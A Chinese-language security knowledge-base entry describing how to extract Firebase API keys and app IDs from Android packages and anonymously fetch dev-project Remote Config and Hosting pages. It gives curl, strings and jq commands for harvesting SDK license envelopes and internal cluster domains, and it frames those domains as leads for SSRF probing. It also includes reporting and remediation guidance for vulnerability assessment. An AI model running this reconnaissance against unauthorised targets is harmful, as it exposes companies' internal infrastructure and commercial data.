# Firebase「dev/非产业」项目 Remote Config + 同项目 Hosting 站点匿名可读

> 姊妹条目：`kb:firebase-remote-config-rest-unauth-fetch-apk-apikey`（产线项目 26 条配置的取法）。
> 本条补的是**多环境项目枚举**与**dev 项目特有泄露物**（第三方 SDK 许可证、内部 K8s 域名、发版日历）。

## 0. 一句话结论
同一个 App 包内通常内嵌 **不止一个** Firebase 项目（prod / dev / tst）。产业项目只泄露 API 拓扑，
**dev 项目往往泄露更多**：第三方 SDK 的 `LicenseEnvelope`（含签名 extraData 与到期日）、
内部 OpenShift/K8s 服务域名、各测试环境后端基址；其同名 Firebase Hosting 站点
`<PROJECT_ID>.web.app` 还可能挂着内部发版日历。

## 1. 前置条件
- 目标有公开可分发的 Android/iOS 包（应用商店镜像、官网、APKPure）。
- 能从包里取到 **API key（AIza…）** 与 **appId（1:<project_number>:android:<hash>）**。
- 项目未强制 App Check，且 key 未做「仅限包名+签名」限制。
- 无需账号、无需安装 App、`app_instance_id` 随便给一个 UUIDv4。
- 只读。不要碰任何 PATCH/updateMask 写接口。

## 2. 先把「全部」三要素抠出来（关键：多环境）
```bash
# Flutter / Dart AOT：libapp.so 里通常是明文
unzip -l app.apk | grep -E 'lib/.*/libapp\.so'
unzip -o app.apk 'lib/*/libapp.so' -d apk_x/
file apk_x/lib/*/libapp.so          # ELF=未加固；几十 KB blob=已加固

strings -a apk_x/lib/*/libapp.so | grep -Eo 'AIza[0-9A-Za-z_-]{35}' | sort -u
strings -a apk_x/lib/*/libapp.so | grep -Eo '1:[0-9]+:(android|ios):[0-9a-f]+' | sort -u
strings -a apk_x/lib/*/libapp.so | grep -iE 'projects/[a-z0-9-]+|firebaseio\.com|\.web\.app|\.firebaseapp\.com' | sort -u

# 非 Flutter：扫 dex / resources.arsc
unzip -o app.apk 'classes*.dex' 'resources.arsc' -d apk_x/
strings -a apk_x/classes*.dex | grep -Eo 'AIza[0-9A-Za-z_-]{35}' | sort -u
strings -a apk_x/resources.arsc | grep -iE 'google_app_id|firebase|project_id' | head -50
```
要点：
- **key 与 appId 要配对枚举**：N 把 key × M 个 appId，逐个组合试。
- `PROJECT_ID`（URL 里的项目名）≠ appId 里的 `project_number`，必须从 `google_app_id`、
  `firebase_options`、`projects/<id>` 字符串或 smali 常量里取准确值；**不要用包名猜**。
- 同一 App 的 dev 项目命名常有规律：`<brand>-dev`、`-tst`、`-uat`、`-staging`。拿到一个就能推一串。

## 3. 拉 Remote Config（核心，只读）
```bash
PROJECT_ID='<PROJECT_ID>'      # 例：<brand>-dev
API_KEY='<FIREBASE_API_KEY>'   # AIza...
APP_ID='1:<PROJECT_NUMBER>:android:<HASH>'

curl -sS --noproxy '*' -X POST \
  "https://firebaseremoteconfig.googleapis.com/v1/projects/${PROJECT_ID}/namespaces/firebase:fetch" \
  -H "X-Goog-Api-Key: ${API_KEY}" \
  -H 'Content-Type: application/json' \
  -d "{
        \"app_instance_id\":\"$(uuidgen 2>/dev/null || echo c0ffee00-1111-2222-3333-444455556666)\",
        \"app_id\":\"${APP_ID}\",
        \"language_code\":\"<target-locale>\",
        \"platform_version\":\"33\",
        \"time_zone\":\"<target-tz>\",
        \"app_version\":\"<APK versionName>\",
        \"app_build\":\"<APK versionCode>\",
        \"package_name\":\"<pkg>\"
      }" \
  -o rc.json -w 'HTTP %{http_code}  %{size_download} bytes\n'

jq '.entries|length, .templateVersion' rc.json
jq -r '.entries[].key' rc.json
```

### 判据表
| 现象 | 结论 |
|---|---|
| 200 + `entries` 非空 | **成立**：该项目配置可匿名拉取 |
| 200 + `entries` 为 `[]` | 项目存在但该 appId 无匹配配置；换 app_version/条件 |
| **403** | appId 与 PROJECT_ID 不匹配（最常见），或 key 受限 / 已强制 App Check |
| **400 API_KEY_INVALID** | 该 key 不是 Firebase key 或不属任何项目——APK 里常混着无关 AIza |
| 404 / 项目不存在 | PROJECT_ID 猜错 |

> 做**三态对照**才叫证据：真 appId+真项目 → 200；同 appId 换项目 → 403；随机 appId → 403；
> 这样能证明 200 来自目标项目而不是某种兜底/泛洪命中。

## 4. 返回体里在 dev 项目上挖什么
```bash
# 第三方 SDK 授权（本条最大价值）
jq -r '.entries[] | select(.key|test("licen[cs]e";"i")) | .key + " => " + (.value|.[0:120])' rc.json
# 内部域名 / K8s / OpenShift
jq -r '.entries[] | select(.value|test("k8s|openshift|\\.internal|\\.ad/|\\.local")) | .key+" = "+.value' rc.json
# 各环境后端基址
jq -r '.entries[] | select(.key|test("url|base|endpoint|host";"i")) | .key+" = "+.value' rc.json
# 版本阈值 / 功能开关 / 第三方项目 ID
jq -r '.entries[] | select(.key|test("version|on_off|enable|feature|project";"i")) | .key+" = "+.value' rc.json
```
dev 项目常见的高价值内容：
- **`*_licence_*` / `*_license_*`**：第三方商业 SDK 的 `LicenseEnvelope` JSON
  （`customer`、`documentType:"LicenseEnvelope"`、`license.dateEnd`、`license.extraData` = 签名串，
  通常 2–3KB）。**不要**去解签名或复用它——它的价值是「暴露供应商关系、授权到期时间、
  多平台/多环境授权矩阵」，以及对 SDK 做供应链定位。
- **内部集群域名**：形如 `https://<svc>-frontend.k8sds.<corp>.ad/...`、
  `https://<svc>-frontend-2.k8sds.<corp>.ad/...` —— OpenShift/K8s 内部路由，
  是后续 SSRF/内网探测的方向标（不可直连，只用于路径与命名推测）。
- **各环境 API 基址**：`<api>.example.com/<env>/public-general/public/canales-individuos/mobi-*/v2.0/`
  —— 把 dev/tst 环境直接摆到攻击面上，测试环境通常鉴权更松。
- **未上线主机名**：如 `hacetecliente<tst>.example.com/onboarding/...` —— 新资产测绘线索。
- 运营文案、版本阈值、第三方问卷/分析项目 ID。

## 5. 同项目 Firebase Hosting 站点（容易漏的一步）
```bash
for p in "$PROJECT_ID" ; do
  curl -sS --noproxy '*' -o host.html -w "$p  HTTP %{http_code}  %{size_download}B\n" "https://${p}.web.app/"
done
grep -oiE '<title>[^<]*</title>' host.html
```
判据：200 + 有业务 `<title>`（而非 Firebase 默认 "Site Not Found" / "Welcome to Firebase Hosting"）
＝ 内部站点匿名可读。常见泄露：发版日历（版本号、回归测试起止、上架日期）、
第三方 SDK 许可证到期日、值班/联系方式、内网跳转链接。
另外 `https://<PROJECT_ID>.firebaseapp.com/` 是同一站点的别名，一起试。

## 6. 边界阴性对照（决定 severity，必须做）
```
GET  https://<PROJECT_ID>.firebaseio.com/.json?shallow=true
     → 404  = 没有 RTDB 实例
POST https://datastore.googleapis.com/v1/projects/<PROJECT_ID>:runQuery
     → 401 "API keys are not supported by this API. Expected OAuth2 access token"
GET  https://storage.googleapis.com/storage/v1/b/<PROJECT_ID>.appspot.com/o
     → 401 "Anonymous caller does not have storage.objects.list access … (or it may not exist)"
```
三条都在 → 结论只能写「配置层泄露」，**不能**声称拿到业务数据。反之若某桶回
`NoSuchBucket` / 匿名 200，才升级到数据面（此时直接按对象存储匿名读的判定法继续）。

## 7. 失败排查
1. 403 → 先确认 appId 与 PROJECT_ID 配对；再换包内其他 key；再核对 `package_name`/`app_version`/`app_build`。
2. 400 API_KEY_INVALID → 这把 key 不是 Firebase 的（APK 里常混 Google Maps / 第三方 SDK key）。
3. 200 但 entries 少 → dev 配置按 `app_version`、`platform_version`、`language_code` 条件分发，逐一贴近真实值重试。
4. 项目名猜不中 → 回到 APK，从 `google_app_id` 字符串或 `firebase_options.dart` 常量取；
   再用 `<brand>-dev/-tst/-uat/-staging` 组合枚举，403/404 就别纠缠。
5. 本机挂代理 → 一律 `--noproxy '*'`，否则代理页会造成假 200/假 403。

## 8. 定性与上报要点
- Firebase API key 随 APK 分发，属半公开标识，**不要单独当"泄露凭据"上报**；
  价值在「配置内容」与「dev 项目暴露的商业/架构信息」。
- 报 severity 时说明三件事：① 匿名可读的条目数与关键键；② 泄露物是否含第三方授权/内网域名；
  ③ 数据面是否仍被鉴权（做了哪些阴性对照）。
- 修复建议方向：dev 项目也启用 App Check / 收紧 API key 的包名+签名限制；
  清理 Remote Config 中的授权 envelope 与内网地址（改由后端下发）；
  删除或加访问控制 `<PROJECT_ID>.web.app` 内部站点。